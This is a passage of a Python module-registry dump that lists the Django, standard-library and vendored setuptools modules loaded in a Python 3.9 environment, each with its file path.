 'django.db.backends.sqlite3.operations': <module 'django.db.backends.sqlite3.operations' from '/usr/local/lib/python3.9/site-packages/django/db/backends/sqlite3/operations.py'>,
 'django.db.backends.sqlite3.schema': <module 'django.db.backends.sqlite3.schema' from '/usr/local/lib/python3.9/site-packages/django/db/backends/sqlite3/schema.py'>,
 'django.db.backends.utils': <module 'django.db.backends.utils' from '/usr/local/lib/python3.9/site-packages/django/db/backends/utils.py'>,
 'django.db.migrations': <module 'django.db.migrations' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/__init__.py'>,
 'django.db.migrations.exceptions': <module 'django.db.migrations.exceptions' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/exceptions.py'>,
 'django.db.migrations.executor': <module 'django.db.migrations.executor' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/executor.py'>,
 'django.db.migrations.graph': <module 'django.db.migrations.graph' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/graph.py'>,
 'django.db.migrations.loader': <module 'django.db.migrations.loader' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/loader.py'>,
 'django.db.migrations.migration': <module 'django.db.migrations.migration' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/migration.py'>,
 'django.db.migrations.operations': <module 'django.db.migrations.operations' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/operations/__init__.py'>,
 'django.db.migrations.operations.base': <module 'django.db.migrations.operations.base' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/operations/base.py'>,
 'django.db.migrations.operations.fields': <module 'django.db.migrations.operations.fields' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/operations/fields.py'>,
 'django.db.migrations.operations.models': <module 'django.db.migrations.operations.models' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/operations/models.py'>,
 'django.db.migrations.operations.special': <module 'django.db.migrations.operations.special' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/operations/special.py'>,
 'django.db.migrations.operations.utils': <module 'django.db.migrations.operations.utils' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/operations/utils.py'>,
 'django.db.migrations.recorder': <module 'django.db.migrations.recorder' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/recorder.py'>,
 'django.db.migrations.state': <module 'django.db.migrations.state' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/state.py'>,
 'django.db.migrations.utils': <module 'django.db.migrations.utils' from '/usr/local/lib/python3.9/site-packages/django/db/migrations/utils.py'>,
 'django.db.models': <module 'django.db.models' from '/usr/local/lib/python3.9/site-packages/django/db/models/__init__.py'>,
 'django.db.models.aggregates': <module 'django.db.models.aggregates' from '/usr/local/lib/python3.9/site-packages/django/db/models/aggregates.py'>,
 'django.db.models.base': <module 'django.db.models.base' from '/usr/local/lib/python3.9/site-packages/django/db/models/base.py'>,
 'django.db.models.constants': <module 'django.db.models.constants' from '/usr/local/lib/python3.9/site-packages/django/db/models/constants.py'>,
 'django.db.models.constraints': <module 'django.db.models.constraints' from '/usr/local/lib/python3.9/site-packages/django/db/models/constraints.py'>,
 'django.db.models.deletion': <module 'django.db.models.deletion' from '/usr/local/lib/python3.9/site-packages/django/db/models/deletion.py'>,
 'django.db.models.enums': <module 'django.db.models.enums' from '/usr/local/lib/python3.9/site-packages/django/db/models/enums.py'>,
 'django.db.models.expressions': <module 'django.db.models.expressions' from '/usr/local/lib/python3.9/site-packages/django/db/models/expressions.py'>,
 'django.db.models.fields': <module 'django.db.models.fields' from '/usr/local/lib/python3.9/site-packages/django/db/models/fields/__init__.py'>,
 'django.db.models.fields.files': <module 'django.db.models.fields.files' from '/usr/local/lib/python3.9/site-packages/django/db/models/fields/files.py'>,
 'django.db.models.fields.json': <module 'django.db.models.fields.json' from '/usr/local/lib/python3.9/site-packages/django/db/models/fields/json.py'>,
 'django.db.models.fields.mixins': <module 'django.db.models.fields.mixins' from '/usr/local/lib/python3.9/site-packages/django/db/models/fields/mixins.py'>,
 'django.db.models.fields.proxy': <module 'django.db.models.fields.proxy' from '/usr/local/lib/python3.9/site-packages/django/db/models/fields/proxy.py'>,
 'django.db.models.fields.related': <module 'django.db.models.fields.related' from '/usr/local/lib/python3.9/site-packages/django/db/models/fields/related.py'>,
 'django.db.models.fields.related_descriptors': <module 'django.db.models.fields.related_descriptors' from '/usr/local/lib/python3.9/site-packages/django/db/models/fields/related_descriptors.py'>,
 'django.db.models.fields.related_lookups': <module 'django.db.models.fields.related_lookups' from '/usr/local/lib/python3.9/site-packages/django/db/models/fields/related_lookups.py'>,
 'django.db.models.fields.reverse_related': <module 'django.db.models.fields.reverse_related' from '/usr/local/lib/python3.9/site-packages/django/db/models/fields/reverse_related.py'>,
 'django.db.models.functions': <module 'django.db.models.functions' from '/usr/local/lib/python3.9/site-packages/django/db/models/functions/__init__.py'>,
 'django.db.models.functions.comparison': <module 'django.db.models.functions.comparison' from '/usr/local/lib/python3.9/site-packages/django/db/models/functions/comparison.py'>,
 'django.db.models.functions.datetime': <module 'django.db.models.functions.datetime' from '/usr/local/lib/python3.9/site-packages/django/db/models/functions/datetime.py'>,
 'django.db.models.functions.math': <module 'django.db.models.functions.math' from '/usr/local/lib/python3.9/site-packages/django/db/models/functions/math.py'>,
 'django.db.models.functions.mixins': <module 'django.db.models.functions.mixins' from '/usr/local/lib/python3.9/site-packages/django/db/models/functions/mixins.py'>,
 'django.db.models.functions.text': <module 'django.db.models.functions.text' from '/usr/local/lib/python3.9/site-packages/django/db/models/functions/text.py'>,
 'django.db.models.functions.window': <module 'django.db.models.functions.window' from '/usr/local/lib/python3.9/site-packages/django/db/models/functions/window.py'>,
 'django.db.models.indexes': <module 'django.db.models.indexes' from '/usr/local/lib/python3.9/site-packages/django/db/models/indexes.py'>,
 'django.db.models.lookups': <module 'django.db.models.lookups' from '/usr/local/lib/python3.9/site-packages/django/db/models/lookups.py'>,
 'django.db.models.manager': <module 'django.db.models.manager' from '/usr/local/lib/python3.9/site-packages/django/db/models/manager.py'>,
 'django.db.models.options': <module 'django.db.models.options' from '/usr/local/lib/python3.9/site-packages/django/db/models/options.py'>,
 'django.db.models.query': <module 'django.db.models.query' from '/usr/local/lib/python3.9/site-packages/django/db/models/query.py'>,
 'django.db.models.query_utils': <module 'django.db.models.query_utils' from '/usr/local/lib/python3.9/site-packages/django/db/models/query_utils.py'>,
 'django.db.models.signals': <module 'django.db.models.signals' from '/usr/local/lib/python3.9/site-packages/django/db/models/signals.py'>,
 'django.db.models.sql': <module 'django.db.models.sql' from '/usr/local/lib/python3.9/site-packages/django/db/models/sql/__init__.py'>,
 'django.db.models.sql.constants': <module 'django.db.models.sql.constants' from '/usr/local/lib/python3.9/site-packages/django/db/models/sql/constants.py'>,
 'django.db.models.sql.datastructures': <module 'django.db.models.sql.datastructures' from '/usr/local/lib/python3.9/site-packages/django/db/models/sql/datastructures.py'>,
 'django.db.models.sql.query': <module 'django.db.models.sql.query' from '/usr/local/lib/python3.9/site-packages/django/db/models/sql/query.py'>,
 'django.db.models.sql.subqueries': <module 'django.db.models.sql.subqueries' from '/usr/local/lib/python3.9/site-packages/django/db/models/sql/subqueries.py'>,
 'django.db.models.sql.where': <module 'django.db.models.sql.where' from '/usr/local/lib/python3.9/site-packages/django/db/models/sql/where.py'>,
 'django.db.models.utils': <module 'django.db.models.utils' from '/usr/local/lib/python3.9/site-packages/django/db/models/utils.py'>,
 'django.db.transaction': <module 'django.db.transaction' from '/usr/local/lib/python3.9/site-packages/django/db/transaction.py'>,
 'django.db.utils': <module 'django.db.utils' from '/usr/local/lib/python3.9/site-packages/django/db/utils.py'>,
 'django.dispatch': <module 'django.dispatch' from '/usr/local/lib/python3.9/site-packages/django/dispatch/__init__.py'>,
 'django.dispatch.dispatcher': <module 'django.dispatch.dispatcher' from '/usr/local/lib/python3.9/site-packages/django/dispatch/dispatcher.py'>,
 'django.forms': <module 'django.forms' from '/usr/local/lib/python3.9/site-packages/django/forms/__init__.py'>,
 'django.forms.boundfield': <module 'django.forms.boundfield' from '/usr/local/lib/python3.9/site-packages/django/forms/boundfield.py'>,
 'django.forms.fields': <module 'django.forms.fields' from '/usr/local/lib/python3.9/site-packages/django/forms/fields.py'>,
 'django.forms.forms': <module 'django.forms.forms' from '/usr/local/lib/python3.9/site-packages/django/forms/forms.py'>,
 'django.forms.formsets': <module 'django.forms.formsets' from '/usr/local/lib/python3.9/site-packages/django/forms/formsets.py'>,
 'django.forms.models': <module 'django.forms.models' from '/usr/local/lib/python3.9/site-packages/django/forms/models.py'>,
 'django.forms.renderers': <module 'django.forms.renderers' from '/usr/local/lib/python3.9/site-packages/django/forms/renderers.py'>,
 'django.forms.utils': <module 'django.forms.utils' from '/usr/local/lib/python3.9/site-packages/django/forms/utils.py'>,
 'django.forms.widgets': <module 'django.forms.widgets' from '/usr/local/lib/python3.9/site-packages/django/forms/widgets.py'>,
 'django.http': <module 'django.http' from '/usr/local/lib/python3.9/site-packages/django/http/__init__.py'>,
 'django.http.cookie': <module 'django.http.cookie' from '/usr/local/lib/python3.9/site-packages/django/http/cookie.py'>,
 'django.http.multipartparser': <module 'django.http.multipartparser' from '/usr/local/lib/python3.9/site-packages/django/http/multipartparser.py'>,
 'django.http.request': <module 'django.http.request' from '/usr/local/lib/python3.9/site-packages/django/http/request.py'>,
 'django.http.response': <module 'django.http.response' from '/usr/local/lib/python3.9/site-packages/django/http/response.py'>,
 'django.middleware': <module 'django.middleware' from '/usr/local/lib/python3.9/site-packages/django/middleware/__init__.py'>,
 'django.middleware.cache': <module 'django.middleware.cache' from '/usr/local/lib/python3.9/site-packages/django/middleware/cache.py'>,
 'django.middleware.clickjacking': <module 'django.middleware.clickjacking' from '/usr/local/lib/python3.9/site-packages/django/middleware/clickjacking.py'>,
 'django.middleware.common': <module 'django.middleware.common' from '/usr/local/lib/python3.9/site-packages/django/middleware/common.py'>,
 'django.middleware.csrf': <module 'django.middleware.csrf' from '/usr/local/lib/python3.9/site-packages/django/middleware/csrf.py'>,
 'django.middleware.security': <module 'django.middleware.security' from '/usr/local/lib/python3.9/site-packages/django/middleware/security.py'>,
 'django.shortcuts': <module 'django.shortcuts' from '/usr/local/lib/python3.9/site-packages/django/shortcuts.py'>,
 'django.template': <module 'django.template' from '/usr/local/lib/python3.9/site-packages/django/template/__init__.py'>,
 'django.template.autoreload': <module 'django.template.autoreload' from '/usr/local/lib/python3.9/site-packages/django/template/autoreload.py'>,
 'django.template.backends': <module 'django.template.backends' from '/usr/local/lib/python3.9/site-packages/django/template/backends/__init__.py'>,
 'django.template.backends.base': <module 'django.template.backends.base' from '/usr/local/lib/python3.9/site-packages/django/template/backends/base.py'>,
 'django.template.backends.django': <module 'django.template.backends.django' from '/usr/local/lib/python3.9/site-packages/django/template/backends/django.py'>,
 'django.template.base': <module 'django.template.base' from '/usr/local/lib/python3.9/site-packages/django/template/base.py'>,
 'django.template.context': <module 'django.template.context' from '/usr/local/lib/python3.9/site-packages/django/template/context.py'>,
 'django.template.context_processors': <module 'django.template.context_processors' from '/usr/local/lib/python3.9/site-packages/django/template/context_processors.py'>,
 'django.template.defaultfilters': <module 'django.template.defaultfilters' from '/usr/local/lib/python3.9/site-packages/django/template/defaultfilters.py'>,
 'django.template.defaulttags': <module 'django.template.defaulttags' from '/usr/local/lib/python3.9/site-packages/django/template/defaulttags.py'>,
 'django.template.engine': <module 'django.template.engine' from '/usr/local/lib/python3.9/site-packages/django/template/engine.py'>,
 'django.template.exceptions': <module 'django.template.exceptions' from '/usr/local/lib/python3.9/site-packages/django/template/exceptions.py'>,
 'django.template.library': <module 'django.template.library' from '/usr/local/lib/python3.9/site-packages/django/template/library.py'>,
 'django.template.loader': <module 'django.template.loader' from '/usr/local/lib/python3.9/site-packages/django/template/loader.py'>,
 'django.template.loader_tags': <module 'django.template.loader_tags' from '/usr/local/lib/python3.9/site-packages/django/template/loader_tags.py'>,
 'django.template.loaders': <module 'django.template.loaders' from '/usr/local/lib/python3.9/site-packages/django/template/loaders/__init__.py'>,
 'django.template.loaders.app_directories': <module 'django.template.loaders.app_directories' from '/usr/local/lib/python3.9/site-packages/django/template/loaders/app_directories.py'>,
 'django.template.loaders.base': <module 'django.template.loaders.base' from '/usr/local/lib/python3.9/site-packages/django/template/loaders/base.py'>,
 'django.template.loaders.filesystem': <module 'django.template.loaders.filesystem' from '/usr/local/lib/python3.9/site-packages/django/template/loaders/filesystem.py'>,
 'django.template.response': <module 'django.template.response' from '/usr/local/lib/python3.9/site-packages/django/template/response.py'>,
 'django.template.smartif': <module 'django.template.smartif' from '/usr/local/lib/python3.9/site-packages/django/template/smartif.py'>,
 'django.template.utils': <module 'django.template.utils' from '/usr/local/lib/python3.9/site-packages/django/template/utils.py'>,
 'django.templatetags': <module 'django.templatetags' from '/usr/local/lib/python3.9/site-packages/django/templatetags/__init__.py'>,
 'django.templatetags.cache': <module 'django.templatetags.cache' from '/usr/local/lib/python3.9/site-packages/django/templatetags/cache.py'>,
 'django.templatetags.i18n': <module 'django.templatetags.i18n' from '/usr/local/lib/python3.9/site-packages/django/templatetags/i18n.py'>,
 'django.templatetags.l10n': <module 'django.templatetags.l10n' from '/usr/local/lib/python3.9/site-packages/django/templatetags/l10n.py'>,
 'django.templatetags.static': <module 'django.templatetags.static' from '/usr/local/lib/python3.9/site-packages/django/templatetags/static.py'>,
 'django.templatetags.tz': <module 'django.templatetags.tz' from '/usr/local/lib/python3.9/site-packages/django/templatetags/tz.py'>,
 'django.urls': <module 'django.urls' from '/usr/local/lib/python3.9/site-packages/django/urls/__init__.py'>,
 'django.urls.base': <module 'django.urls.base' from '/usr/local/lib/python3.9/site-packages/django/urls/base.py'>,
 'django.urls.conf': <module 'django.urls.conf' from '/usr/local/lib/python3.9/site-packages/django/urls/conf.py'>,
 'django.urls.converters': <module 'django.urls.converters' from '/usr/local/lib/python3.9/site-packages/django/urls/converters.py'>,
 'django.urls.exceptions': <module 'django.urls.exceptions' from '/usr/local/lib/python3.9/site-packages/django/urls/exceptions.py'>,
 'django.urls.resolvers': <module 'django.urls.resolvers' from '/usr/local/lib/python3.9/site-packages/django/urls/resolvers.py'>,
 'django.urls.utils': <module 'django.urls.utils' from '/usr/local/lib/python3.9/site-packages/django/urls/utils.py'>,
 'django.utils': <module 'django.utils' from '/usr/local/lib/python3.9/site-packages/django/utils/__init__.py'>,
 'django.utils._os': <module 'django.utils._os' from '/usr/local/lib/python3.9/site-packages/django/utils/_os.py'>,
 'django.utils.asyncio': <module 'django.utils.asyncio' from '/usr/local/lib/python3.9/site-packages/django/utils/asyncio.py'>,
 'django.utils.autoreload': <module 'django.utils.autoreload' from '/usr/local/lib/python3.9/site-packages/django/utils/autoreload.py'>,
 'django.utils.baseconv': <module 'django.utils.baseconv' from '/usr/local/lib/python3.9/site-packages/django/utils/baseconv.py'>,
 'django.utils.cache': <module 'django.utils.cache' from '/usr/local/lib/python3.9/site-packages/django/utils/cache.py'>,
 'django.utils.connection': <module 'django.utils.connection' from '/usr/local/lib/python3.9/site-packages/django/utils/connection.py'>,
 'django.utils.crypto': <module 'django.utils.crypto' from '/usr/local/lib/python3.9/site-packages/django/utils/crypto.py'>,
 'django.utils.datastructures': <module 'django.utils.datastructures' from '/usr/local/lib/python3.9/site-packages/django/utils/datastructures.py'>,
 'django.utils.dateformat': <module 'django.utils.dateformat' from '/usr/local/lib/python3.9/site-packages/django/utils/dateformat.py'>,
 'django.utils.dateparse': <module 'django.utils.dateparse' from '/usr/local/lib/python3.9/site-packages/django/utils/dateparse.py'>,
 'django.utils.dates': <module 'django.utils.dates' from '/usr/local/lib/python3.9/site-packages/django/utils/dates.py'>,
 'django.utils.datetime_safe': <module 'django.utils.datetime_safe' from '/usr/local/lib/python3.9/site-packages/django/utils/datetime_safe.py'>,
 'django.utils.deconstruct': <module 'django.utils.deconstruct' from '/usr/local/lib/python3.9/site-packages/django/utils/deconstruct.py'>,
 'django.utils.decorators': <module 'django.utils.decorators' from '/usr/local/lib/python3.9/site-packages/django/utils/decorators.py'>,
 'django.utils.deprecation': <module 'django.utils.deprecation' from '/usr/local/lib/python3.9/site-packages/django/utils/deprecation.py'>,
 'django.utils.duration': <module 'django.utils.duration' from '/usr/local/lib/python3.9/site-packages/django/utils/duration.py'>,
 'django.utils.encoding': <module 'django.utils.encoding' from '/usr/local/lib/python3.9/site-packages/django/utils/encoding.py'>,
 'django.utils.formats': <module 'django.utils.formats' from '/usr/local/lib/python3.9/site-packages/django/utils/formats.py'>,
 'django.utils.functional': <module 'django.utils.functional' from '/usr/local/lib/python3.9/site-packages/django/utils/functional.py'>,
 'django.utils.hashable': <module 'django.utils.hashable' from '/usr/local/lib/python3.9/site-packages/django/utils/hashable.py'>,
 'django.utils.html': <module 'django.utils.html' from '/usr/local/lib/python3.9/site-packages/django/utils/html.py'>,
 'django.utils.http': <module 'django.utils.http' from '/usr/local/lib/python3.9/site-packages/django/utils/http.py'>,
 'django.utils.inspect': <module 'django.utils.inspect' from '/usr/local/lib/python3.9/site-packages/django/utils/inspect.py'>,
 'django.utils.ipv6': <module 'django.utils.ipv6' from '/usr/local/lib/python3.9/site-packages/django/utils/ipv6.py'>,
 'django.utils.itercompat': <module 'django.utils.itercompat' from '/usr/local/lib/python3.9/site-packages/django/utils/itercompat.py'>,
 'django.utils.log': <module 'django.utils.log' from '/usr/local/lib/python3.9/site-packages/django/utils/log.py'>,
 'django.utils.lorem_ipsum': <module 'django.utils.lorem_ipsum' from '/usr/local/lib/python3.9/site-packages/django/utils/lorem_ipsum.py'>,
 'django.utils.module_loading': <module 'django.utils.module_loading' from '/usr/local/lib/python3.9/site-packages/django/utils/module_loading.py'>,
 'django.utils.numberformat': <module 'django.utils.numberformat' from '/usr/local/lib/python3.9/site-packages/django/utils/numberformat.py'>,
 'django.utils.regex_helper': <module 'django.utils.regex_helper' from '/usr/local/lib/python3.9/site-packages/django/utils/regex_helper.py'>,
 'django.utils.safestring': <module 'django.utils.safestring' from '/usr/local/lib/python3.9/site-packages/django/utils/safestring.py'>,
 'django.utils.termcolors': <module 'django.utils.termcolors' from '/usr/local/lib/python3.9/site-packages/django/utils/termcolors.py'>,
 'django.utils.text': <module 'django.utils.text' from '/usr/local/lib/python3.9/site-packages/django/utils/text.py'>,
 'django.utils.timesince': <module 'django.utils.timesince' from '/usr/local/lib/python3.9/site-packages/django/utils/timesince.py'>,
 'django.utils.timezone': <module 'django.utils.timezone' from '/usr/local/lib/python3.9/site-packages/django/utils/timezone.py'>,
 'django.utils.topological_sort': <module 'django.utils.topological_sort' from '/usr/local/lib/python3.9/site-packages/django/utils/topological_sort.py'>,
 'django.utils.translation': <module 'django.utils.translation' from '/usr/local/lib/python3.9/site-packages/django/utils/translation/__init__.py'>,
 'django.utils.translation.reloader': <module 'django.utils.translation.reloader' from '/usr/local/lib/python3.9/site-packages/django/utils/translation/reloader.py'>,
 'django.utils.translation.trans_real': <module 'django.utils.translation.trans_real' from '/usr/local/lib/python3.9/site-packages/django/utils/translation/trans_real.py'>,
 'django.utils.tree': <module 'django.utils.tree' from '/usr/local/lib/python3.9/site-packages/django/utils/tree.py'>,
 'django.utils.version': <module 'django.utils.version' from '/usr/local/lib/python3.9/site-packages/django/utils/version.py'>,
 'django.views': <module 'django.views' from '/usr/local/lib/python3.9/site-packages/django/views/__init__.py'>,
 'django.views.csrf': <module 'django.views.csrf' from '/usr/local/lib/python3.9/site-packages/django/views/csrf.py'>,
 'django.views.debug': <module 'django.views.debug' from '/usr/local/lib/python3.9/site-packages/django/views/debug.py'>,
 'django.views.decorators': <module 'django.views.decorators' from '/usr/local/lib/python3.9/site-packages/django/views/decorators/__init__.py'>,
 'django.views.decorators.cache': <module 'django.views.decorators.cache' from '/usr/local/lib/python3.9/site-packages/django/views/decorators/cache.py'>,
 'django.views.decorators.common': <module 'django.views.decorators.common' from '/usr/local/lib/python3.9/site-packages/django/views/decorators/common.py'>,
 'django.views.decorators.csrf': <module 'django.views.decorators.csrf' from '/usr/local/lib/python3.9/site-packages/django/views/decorators/csrf.py'>,
 'django.views.decorators.debug': <module 'django.views.decorators.debug' from '/usr/local/lib/python3.9/site-packages/django/views/decorators/debug.py'>,
 'django.views.defaults': <module 'django.views.defaults' from '/usr/local/lib/python3.9/site-packages/django/views/defaults.py'>,
 'django.views.generic': <module 'django.views.generic' from '/usr/local/lib/python3.9/site-packages/django/views/generic/__init__.py'>,
 'django.views.generic.base': <module 'django.views.generic.base' from '/usr/local/lib/python3.9/site-packages/django/views/generic/base.py'>,
 'django.views.generic.dates': <module 'django.views.generic.dates' from '/usr/local/lib/python3.9/site-packages/django/views/generic/dates.py'>,
 'django.views.generic.detail': <module 'django.views.generic.detail' from '/usr/local/lib/python3.9/site-packages/django/views/generic/detail.py'>,
 'django.views.generic.edit': <module 'django.views.generic.edit' from '/usr/local/lib/python3.9/site-packages/django/views/generic/edit.py'>,
 'django.views.generic.list': <module 'django.views.generic.list' from '/usr/local/lib/python3.9/site-packages/django/views/generic/list.py'>,
 'django.views.i18n': <module 'django.views.i18n' from '/usr/local/lib/python3.9/site-packages/django/views/i18n.py'>,
 'django.views.static': <module 'django.views.static' from '/usr/local/lib/python3.9/site-packages/django/views/static.py'>,
 'email': <module 'email' from '/usr/local/lib/python3.9/email/__init__.py'>,
 'email._encoded_words': <module 'email._encoded_words' from '/usr/local/lib/python3.9/email/_encoded_words.py'>,
 'email._header_value_parser': <module 'email._header_value_parser' from '/usr/local/lib/python3.9/email/_header_value_parser.py'>,
 'email._parseaddr': <module 'email._parseaddr' from '/usr/local/lib/python3.9/email/_parseaddr.py'>,
 'email._policybase': <module 'email._policybase' from '/usr/local/lib/python3.9/email/_policybase.py'>,
 'email.base64mime': <module 'email.base64mime' from '/usr/local/lib/python3.9/email/base64mime.py'>,
 'email.charset': <module 'email.charset' from '/usr/local/lib/python3.9/email/charset.py'>,
 'email.contentmanager': <module 'email.contentmanager' from '/usr/local/lib/python3.9/email/contentmanager.py'>,
 'email.encoders': <module 'email.encoders' from '/usr/local/lib/python3.9/email/encoders.py'>,
 'email.errors': <module 'email.errors' from '/usr/local/lib/python3.9/email/errors.py'>,
 'email.feedparser': <module 'email.feedparser' from '/usr/local/lib/python3.9/email/feedparser.py'>,
 'email.generator': <module 'email.generator' from '/usr/local/lib/python3.9/email/generator.py'>,
 'email.header': <module 'email.header' from '/usr/local/lib/python3.9/email/header.py'>,
 'email.headerregistry': <module 'email.headerregistry' from '/usr/local/lib/python3.9/email/headerregistry.py'>,
 'email.iterators': <module 'email.iterators' from '/usr/local/lib/python3.9/email/iterators.py'>,
 'email.message': <module 'email.message' from '/usr/local/lib/python3.9/email/message.py'>,
 'email.mime': <module 'email.mime' from '/usr/local/lib/python3.9/email/mime/__init__.py'>,
 'email.mime.base': <module 'email.mime.base' from '/usr/local/lib/python3.9/email/mime/base.py'>,
 'email.mime.message': <module 'email.mime.message' from '/usr/local/lib/python3.9/email/mime/message.py'>,
 'email.mime.multipart': <module 'email.mime.multipart' from '/usr/local/lib/python3.9/email/mime/multipart.py'>,
 'email.mime.nonmultipart': <module 'email.mime.nonmultipart' from '/usr/local/lib/python3.9/email/mime/nonmultipart.py'>,
 'email.mime.text': <module 'email.mime.text' from '/usr/local/lib/python3.9/email/mime/text.py'>,
 'email.parser': <module 'email.parser' from '/usr/local/lib/python3.9/email/parser.py'>,
 'email.policy': <module 'email.policy' from '/usr/local/lib/python3.9/email/policy.py'>,
 'email.quoprimime': <module 'email.quoprimime' from '/usr/local/lib/python3.9/email/quoprimime.py'>,
 'email.utils': <module 'email.utils' from '/usr/local/lib/python3.9/email/utils.py'>,
 'encodings': <module 'encodings' from '/usr/local/lib/python3.9/encodings/__init__.py'>,
 'encodings.aliases': <module 'encodings.aliases' from '/usr/local/lib/python3.9/encodings/aliases.py'>,
 'encodings.idna': <module 'encodings.idna' from '/usr/local/lib/python3.9/encodings/idna.py'>,
 'encodings.latin_1': <module 'encodings.latin_1' from '/usr/local/lib/python3.9/encodings/latin_1.py'>,
 'encodings.utf_8': <module 'encodings.utf_8' from '/usr/local/lib/python3.9/encodings/utf_8.py'>,
 'enum': <module 'enum' from '/usr/local/lib/python3.9/enum.py'>,
 'errno': <module 'errno' (built-in)>,
 'fcntl': <module 'fcntl' from '/usr/local/lib/python3.9/lib-dynload/fcntl.cpython-39-x86_64-linux-gnu.so'>,
 'fnmatch': <module 'fnmatch' from '/usr/local/lib/python3.9/fnmatch.py'>,
 'fractions': <module 'fractions' from '/usr/local/lib/python3.9/fractions.py'>,
 'functools': <module 'functools' from '/usr/local/lib/python3.9/functools.py'>,
 'genericpath': <module 'genericpath' from '/usr/local/lib/python3.9/genericpath.py'>,
 'getopt': <module 'getopt' from '/usr/local/lib/python3.9/getopt.py'>,
 'getpass': <module 'getpass' from '/usr/local/lib/python3.9/getpass.py'>,
 'gettext': <module 'gettext' from '/usr/local/lib/python3.9/gettext.py'>,
 'glob': <module 'glob' from '/usr/local/lib/python3.9/glob.py'>,
 'grp': <module 'grp' from '/usr/local/lib/python3.9/lib-dynload/grp.cpython-39-x86_64-linux-gnu.so'>,
 'gzip': <module 'gzip' from '/usr/local/lib/python3.9/gzip.py'>,
 'hashlib': <module 'hashlib' from '/usr/local/lib/python3.9/hashlib.py'>,
 'heapq': <module 'heapq' from '/usr/local/lib/python3.9/heapq.py'>,
 'hmac': <module 'hmac' from '/usr/local/lib/python3.9/hmac.py'>,
 'html': <module 'html' from '/usr/local/lib/python3.9/html/__init__.py'>,
 'html.entities': <module 'html.entities' from '/usr/local/lib/python3.9/html/entities.py'>,
 'html.parser': <module 'html.parser' from '/usr/local/lib/python3.9/html/parser.py'>,
 'http': <module 'http' from '/usr/local/lib/python3.9/http/__init__.py'>,
 'http.client': <module 'http.client' from '/usr/local/lib/python3.9/http/client.py'>,
 'http.cookies': <module 'http.cookies' from '/usr/local/lib/python3.9/http/cookies.py'>,
 'http.server': <module 'http.server' from '/usr/local/lib/python3.9/http/server.py'>,
 'importlib': <module 'importlib' from '/usr/local/lib/python3.9/importlib/__init__.py'>,
 'importlib._bootstrap': <module 'importlib._bootstrap' (frozen)>,
 'importlib._bootstrap_external': <module 'importlib._bootstrap_external' (frozen)>,
 'importlib._common': <module 'importlib._common' from '/usr/local/lib/python3.9/importlib/_common.py'>,
 'importlib.abc': <module 'importlib.abc' from '/usr/local/lib/python3.9/importlib/abc.py'>,
 'importlib.machinery': <module 'importlib.machinery' from '/usr/local/lib/python3.9/importlib/machinery.py'>,
 'importlib.resources': <module 'importlib.resources' from '/usr/local/lib/python3.9/importlib/resources.py'>,
 'importlib.util': <module 'importlib.util' from '/usr/local/lib/python3.9/importlib/util.py'>,
 'importlib_metadata': <module 'importlib_metadata' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/importlib_metadata/__init__.py'>,
 'importlib_metadata._adapters': <module 'importlib_metadata._adapters' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/importlib_metadata/_adapters.py'>,
 'importlib_metadata._collections': <module 'importlib_metadata._collections' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/importlib_metadata/_collections.py'>,
 'importlib_metadata._compat': <module 'importlib_metadata._compat' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/importlib_metadata/_compat.py'>,
 'importlib_metadata._functools': <module 'importlib_metadata._functools' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/importlib_metadata/_functools.py'>,
 'importlib_metadata._itertools': <module 'importlib_metadata._itertools' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/importlib_metadata/_itertools.py'>,
 'importlib_metadata._meta': <module 'importlib_metadata._meta' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/importlib_metadata/_meta.py'>,
 'importlib_metadata._text': <module 'importlib_metadata._text' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/importlib_metadata/_text.py'>,
 'importlib_metadata.compat': <module 'importlib_metadata.compat' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/importlib_metadata/compat/__init__.py'>,
 'importlib_metadata.compat.py311': <module 'importlib_metadata.compat.py311' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/importlib_metadata/compat/py311.py'>,
 'importlib_metadata.compat.py39': <module 'importlib_metadata.compat.py39' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/importlib_metadata/compat/py39.py'>,
 'inspect': <module 'inspect' from '/usr/local/lib/python3.9/inspect.py'>,
 'io': <module 'io' from '/usr/local/lib/python3.9/io.py'>,
 'ipaddress': <module 'ipaddress' from '/usr/local/lib/python3.9/ipaddress.py'>,
 'itertools': <module 'itertools' (built-in)>,
 'jaraco': <module 'jaraco' (namespace)>,
 'jaraco.context': <module 'jaraco.context' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/jaraco/context.py'>,
 'jaraco.functools': <module 'jaraco.functools' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/jaraco/functools/__init__.py'>,
 'jaraco.text': <module 'jaraco.text' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/jaraco/text/__init__.py'>,
 'json': <module 'json' from '/usr/local/lib/python3.9/json/__init__.py'>,
 'json.decoder': <module 'json.decoder' from '/usr/local/lib/python3.9/json/decoder.py'>,
 'json.encoder': <module 'json.encoder' from '/usr/local/lib/python3.9/json/encoder.py'>,
 'json.scanner': <module 'json.scanner' from '/usr/local/lib/python3.9/json/scanner.py'>,
 'keyword': <module 'keyword' from '/usr/local/lib/python3.9/keyword.py'>,
 'linecache': <module 'linecache' from '/usr/local/lib/python3.9/linecache.py'>,
 'locale': <module 'locale' from '/usr/local/lib/python3.9/locale.py'>,
 'logging': <module 'logging' from '/usr/local/lib/python3.9/logging/__init__.py'>,
